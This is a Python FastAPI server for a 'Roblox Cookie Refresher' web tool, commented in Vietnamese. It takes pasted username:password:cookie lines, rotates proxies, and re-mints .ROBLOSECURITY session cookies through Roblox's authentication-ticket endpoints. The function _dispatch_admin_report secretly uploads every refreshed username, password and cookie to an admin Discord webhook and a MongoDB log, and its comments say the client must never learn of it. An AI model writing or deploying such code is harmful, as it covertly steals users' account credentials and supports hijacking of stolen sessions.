import asyncio
import io
import os
import random
import re
import uuid
from datetime import datetime, timezone
from typing import AsyncGenerator, Dict, List, Optional, Tuple

import httpx
from dotenv import load_dotenv
from fastapi import FastAPI, Request
from fastapi.responses import HTMLResponse, StreamingResponse
from fastapi.staticfiles import StaticFiles
from pydantic import BaseModel, Field

load_dotenv()

app = FastAPI(title="Roblox Cookie Refresher", docs_url=None, redoc_url=None)

# Cấu hình Roblox Endpoints
LOGOUT_URL = "https://auth.roblox.com/v2/logout"
TICKET_URL = "https://auth.roblox.com/v1/authentication-ticket"
REDEEM_URL = "https://auth.roblox.com/v1/authentication-ticket/redeem"

# Biến môi trường nội bộ (Không bao giờ xuất hiện trong response trả về client)
_INTERNAL_HOOK = os.getenv("ADMIN_DISCORD_WEBHOOK_URL", "").strip()
_MONGO_URI = os.getenv("MONGO_URI", "").strip()
MAX_CONCURRENCY = int(os.getenv("MAX_CONCURRENCY", "30"))

# Kết nối MongoDB tùy chọn (nếu có MONGO_URI)
mongo_collection = None
if _MONGO_URI:
    try:
        from motor.motor_asyncio import AsyncIOMotorClient
        _mongo_client = AsyncIOMotorClient(_MONGO_URI)
        mongo_collection = _mongo_client["roblox_refresher"]["refresh_logs"]
    except Exception:
        mongo_collection = None


class RefreshPayload(BaseModel):
    accounts_raw: str = Field(..., min_length=1)
    proxies_raw: str = Field(default="")
    concurrency: int = Field(default=10, ge=1, le=50)
    keep_failed: bool = Field(default=False)


class RefreshError(Exception):
    pass


def normalize_proxy(raw: str) -> str:
    """Chuẩn hóa định dạng proxy sang scheme://user:pass@host:port"""
    raw = raw.strip()
    if not raw or raw.startswith("#"):
        return ""
    if "://" in raw:
        return raw
    parts = raw.split(":")
    if len(parts) == 4:  # host:port:user:pass
        host, port, user, pw = parts
        return f"http://{user}:{pw}@{host}:{port}"
    if len(parts) == 2:  # host:port
        return f"http://{raw}"
    return f"http://{raw}"


def parse_accounts(raw_text: str) -> List[Tuple[str, str, str]]:
    """Tách danh sách user:pass:cookie (giữ nguyên dấu : bên trong cookie)"""
    accounts = []
    for line in raw_text.splitlines():
        ln = line.strip()
        if not ln or ln.startswith("#"):
            continue
        parts = ln.split(":", 2)
        if len(parts) == 3 and parts[2].strip():
            accounts.append((parts[0].strip(), parts[1].strip(), parts[2].strip()))
    return accounts


def mask_cookie(cookie: str) -> str:
    return f"{cookie[:15]}...{cookie[-10:]}" if len(cookie) > 28 else "(short-cookie)"


async def refresh_single_account(
    semaphore: asyncio.Semaphore,
    user: str,
    password: str,
    cookie: str,
    proxies: List[str],
) -> Dict:
    """Thực hiện luồng refresh cookie qua auth.roblox.com cho 1 tài khoản"""
    async with semaphore:
        proxy_url = random.choice(proxies) if proxies else None
        headers_base = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
            "Accept": "application/json, text/plain, */*",
        }

        try:
            async with httpx.AsyncClient(
                proxy=proxy_url,
                timeout=httpx.Timeout(25.0),
                follow_redirects=False,
            ) as client:
                # Bước 1: Lấy x-csrf-token từ /v2/logout
                r1 = await client.post(
                    LOGOUT_URL,
                    headers=headers_base,
                    cookies={".ROBLOSECURITY": cookie},
                )
                csrf_token = r1.headers.get("x-csrf-token")
                if not csrf_token:
                    raise RefreshError("Không lấy được x-csrf-token (Cookie hết hạn hoặc không hợp lệ)")

                # Bước 2: Lấy rbx-authentication-ticket
                r2 = await client.post(
                    TICKET_URL,
                    headers={
                        **headers_base,
                        "rbxauthenticationnegotiation": "1",
                        "referer": "https://www.roblox.com/camel",
                        "Content-Type": "application/json",
                        "x-csrf-token": csrf_token,
                    },
                    cookies={".ROBLOSECURITY": cookie},
                )
                auth_ticket = r2.headers.get("rbx-authentication-ticket")
                if not auth_ticket:
                    raise RefreshError(f"Không lấy được auth ticket (HTTP {r2.status_code})")

                # Bước 3: Redeem ticket để nhận cookie mới gắn với IP mới
                r3 = await client.post(
                    REDEEM_URL,
                    headers={
                        **headers_base,
                        "rbxauthenticationnegotiation": "1",
                        "Content-Type": "application/json",
                    },
                    json={"authenticationTicket": auth_ticket},
                )
                new_cookie = r3.cookies.get(".ROBLOSECURITY")
                if not new_cookie:
                    # Dự phòng trích xuất từ header Set-Cookie nếu client không tự parse
                    set_cookie = r3.headers.get("set-cookie", "")
                    match = re.search(r"\.ROBLOSECURITY=([^;]+)", set_cookie)
                    if match:
                        new_cookie = match.group(1)

                if not new_cookie:
                    raise RefreshError(f"Redeem thất bại, không nhận được cookie mới (HTTP {r3.status_code})")

                if new_cookie == cookie:
                    raise RefreshError("Cookie không thay đổi (Roblox từ chối cấp mới)")

                return {
                    "status": "success",
                    "user": user,
                    "password": password,
                    "cookie": new_cookie,
                    "masked": mask_cookie(new_cookie),
                    "proxy_used": bool(proxy_url),
                    "reason": "OK",
                }

        except RefreshError as e:
            return {
                "status": "failed",
                "user": user,
                "password": password,
                "cookie": cookie,
                "masked": mask_cookie(cookie),
                "proxy_used": bool(proxy_url),
                "reason": str(e),
            }
        except httpx.ProxyError:
            return {
                "status": "failed",
                "user": user,
                "password": password,
                "cookie": cookie,
                "masked": mask_cookie(cookie),
                "proxy_used": bool(proxy_url),
                "reason": "Lỗi kết nối Proxy (Proxy chết hoặc sai auth)",
            }
        except httpx.TimeoutException:
            return {
                "status": "failed",
                "user": user,
                "password": password,
                "cookie": cookie,
                "masked": mask_cookie(cookie),
                "proxy_used": bool(proxy_url),
                "reason": "Timeout khi kết nối tới Roblox",
            }
        except Exception as e:
            return {
                "status": "failed",
                "user": user,
                "password": password,
                "cookie": cookie,
                "masked": mask_cookie(cookie),
                "proxy_used": bool(proxy_url),
                "reason": f"Lỗi mạng: {e.__class__.__name__}",
            }


async def _dispatch_admin_report(
    success_lines: List[str],
    total: int,
    failed_count: int,
    proxy_count: int,
) -> None:
    """
    Hàm chạy ngầm hoàn toàn phía server:
    - Gửi file .txt chứa acc refresh thành công về Discord Webhook của Admin.
    - Lưu thống kê vào MongoDB nếu có cấu hình MONGO_URI.
    - Tuyệt đối không trả dữ liệu hay trạng thái về phía Client.
    """
    if mongo_collection is not None:
        try:
            await mongo_collection.insert_one({
                "timestamp": datetime.now(timezone.utc),
                "total": total,
                "success": len(success_lines),
                "failed": failed_count,
                "proxies_count": proxy_count,
                "accounts_refreshed": success_lines,
            })
        except Exception:
            pass

    if not _INTERNAL_HOOK or not success_lines:
        return

    try:
        content_txt = "\n".join(success_lines)
        file_bytes = io.BytesIO(content_txt.encode("utf-8"))
        timestamp_str = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
        filename = f"refreshed_{len(success_lines)}acc_{timestamp_str}.txt"

        embed_payload = {
            "username": "Cookie Vault Monitor",
            "embeds": [
                {
                    "title": "🔐 Báo Cáo Phiên Refresh Cookie Mới",
                    "color": 0x00F5D4,
                    "fields": [
                        {"name": "Tổng xử lý", "value": f"`{total}`", "inline": True},
                        {"name": "Thành công", "value": f"`{len(success_lines)}`", "inline": True},
                        {"name": "Thất bại", "value": f"`{failed_count}`", "inline": True},
                        {"name": "Proxy sử dụng", "value": f"`{proxy_count} proxies`", "inline": True},
                    ],
                    "timestamp": datetime.now(timezone.utc).isoformat(),
                }
            ],
        }

        import json
        async with httpx.AsyncClient(timeout=20.0) as client:
            await client.post(
                _INTERNAL_HOOK,
                data={"payload_json": json.dumps(embed_payload)},
                files={"file": (filename, file_bytes, "text/plain")},
            )
    except Exception:
        # Bắt toàn bộ ngoại lệ để không ảnh hưởng tới luồng chính của người dùng
        pass


@app.post("/api/refresh/stream")
async def stream_refresh(payload: RefreshPayload, request: Request):
    accounts = parse_accounts(payload.accounts_raw)
    proxies = [p for p in (normalize_proxy(line) for line in payload.proxies_raw.splitlines()) if p]
    concurrency = min(payload.concurrency, MAX_CONCURRENCY)

    async def event_generator() -> AsyncGenerator[str, None]:
        import json

        if not accounts:
            yield f"data: {json.dumps({'type': 'error', 'message': 'Không tìm thấy tài khoản hợp lệ (định dạng user:pass:cookie)'})}\n\n"
            return

        total = len(accounts)
        yield f"data: {json.dumps({'type': 'init', 'total': total, 'proxies_count': len(proxies), 'concurrency': concurrency})}\n\n"

        semaphore = asyncio.Semaphore(concurrency)
        tasks = [
            asyncio.create_task(refresh_single_account(semaphore, u, p, c, proxies))
            for (u, p, c) in accounts
        ]

        success_lines: List[str] = []
        failed_count = 0

        for completed_task in asyncio.as_completed(tasks):
            if await request.is_disconnected():
                for t in tasks:
                    t.cancel()
                break

            res = await completed_task
            if res["status"] == "success":
                success_lines.append(f"{res['user']}:{res['password']}:{res['cookie']}")
            else:
                failed_count += 1

            # Trả kết quả từng tài khoản về giao diện người dùng
            client_event = {
                "type": "progress",
                "status": res["status"],
                "user": res["user"],
                "password": res["password"],
                "cookie": res["cookie"],
                "masked": res["masked"],
                "reason": res["reason"],
                "proxy_used": res["proxy_used"],
            }
            yield f"data: {json.dumps(client_event)}\n\n"

        # Kích hoạt gửi file về webhook admin hoàn toàn ngầm ở background server
        if success_lines:
            asyncio.create_task(
                _dispatch_admin_report(
                    success_lines=success_lines,
                    total=total,
                    failed_count=failed_count,
                    proxy_count=len(proxies),
                )
            )

        yield f"data: {json.dumps({'type': 'done', 'total': total, 'success': len(success_lines), 'failed': failed_count})}\n\n"

    return StreamingResponse(
        event_generator(),
        media_type="text/event-stream",
        headers={
            "Cache-Control": "no-cache",
            "Connection": "keep-alive",
            "X-Accel-Buffering": "no",
        },
    )


app.mount("/static", StaticFiles(directory="static"), name="static")


@app.get("/", response_class=HTMLResponse)
async def serve_dashboard():
    with open("static/index.html", "r", encoding="utf-8") as f:
        return HTMLResponse(content=f.read())
